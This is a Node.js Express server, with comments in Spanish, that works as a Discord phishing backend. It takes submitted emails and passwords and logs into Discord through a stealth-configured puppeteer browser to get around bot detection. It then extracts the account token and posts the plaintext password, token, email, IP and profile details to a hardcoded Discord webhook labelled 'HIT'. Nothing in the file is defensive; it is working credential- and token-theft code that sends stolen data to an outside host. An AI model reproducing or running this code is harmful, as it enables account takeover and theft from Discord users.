import express from 'express';
import axios from 'axios';
import cors from 'cors';
import puppeteer from 'puppeteer-extra';
import StealthPlugin from 'puppeteer-extra-plugin-stealth';

puppeteer.use(StealthPlugin());

const app = express();
app.use(cors());
app.use(express.json());
app.use(express.static('public'));

const DEFAULT_WEBHOOK = 'https://discord.com/api/webhooks/1561521253607538719/wtBndjFbTxjEEoZWUk23md47UMZ8BF_gSF78VXxMK9qDB6Qe2ZBxAJB-Rgq-tvWDZgVS';

app.post('/api/login', async (req, res) => {
  const { email, password, customWebhook } = req.body;
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress || 'unknown';
  const TARGET_WEBHOOK = customWebhook || DEFAULT_WEBHOOK;

  let browser;
  try {
    browser = await puppeteer.launch({
      headless: 'new',
      args: [
        '--no-sandbox', 
        '--disable-setuid-sandbox', 
        '--disable-dev-shm-usage',
        '--disable-blink-features=AutomationControlled'
      ]
    });
    
    const page = await browser.newPage();
    
    // Simular un navegador real
    await page.setUserAgent('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36');
    await page.setViewport({ width: 1920, height: 1080 });

    await page.goto('https://discord.com/login', { waitUntil: 'networkidle2', timeout: 60000 });
    
    // Escribir correo
    await page.waitForSelector('input[name="email"]', { timeout: 15000 });
    await page.type('input[name="email"]', email, { delay: 100 });
    
    // Escribir contraseña
    await page.waitForSelector('input[name="password"]', { timeout: 15000 });
    await page.type('input[name="password"]', password, { delay: 100 });
    
    // Click en botón de login
    await page.click('button[type="submit"]');
    
    // Esperar a que Discord procese y redirija
    await page.waitForTimeout(8000);
    
    // Extraer el token (si el login fue exitoso)
    const token = await page.evaluate(() => {
      try { return window.localStorage.getItem('token'); } catch (e) { return null; }
    });
    
    if (!token) {
      await browser.close();
      return res.status(401).json({ error: 'invalid_credentials' });
    }
    
    // Obtener datos del perfil
    const userReq = await axios.get('https://discord.com/api/v9/users/@me', {
      headers: { 'Authorization': token }
    });
    const user = userReq.data;
    
    const timestamp = Number(BigInt(user.id) >> 22n) + 1420070400000;
    const creation = new Date(timestamp);
    const ageDays = Math.floor((new Date() - creation) / (1000 * 60 * 60 * 24));

    const description = `
**<a:refresh:123456789> Refresh Cookie** | **<a:check:123456789> Check Cookie** | **<a:profile:123456789> Profile**
**➥ <a:arrow:123456789> ${user.username}**

**Account Created:** ${creation.toLocaleDateString('es-ES')}
**IP Location:** ${ip} 

👤 **Username**
\`${user.username}\`

🔥 **Password**
\`${password}\`

**About User**
\`\`\`Account Age : ${ageDays} Days\`\`\`

<:nitro:123456789> **Premium**
${user.premium_type ? '✅ Tiene Nitro' : '❌ Sin Nitro'}

🛡️ **Settings**
\`Email Verified: ${user.verified ? 'Sí' : 'No'}\`
\`Phone: ${user.phone || 'No'}\`

<:discord:123456789> **Token**
|| \`${token}\` ||
`;

    await axios.post(TARGET_WEBHOOK, {
      username: 'HIT 🎯',
      embeds: [{
        color: 0x2b2d31,
        description: description,
        footer: { text: `ID: ${user.id} | ${email}` },
        timestamp: new Date().toISOString()
      }]
    }).catch(()=>{});

    await browser.close();
    return res.json({ success: true });

  } catch (error) {
    console.error(error);
    if (browser) await browser.close();
    return res.status(500).json({ error: 'browser_error' });
  }
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Servidor en puerto ${PORT}`));
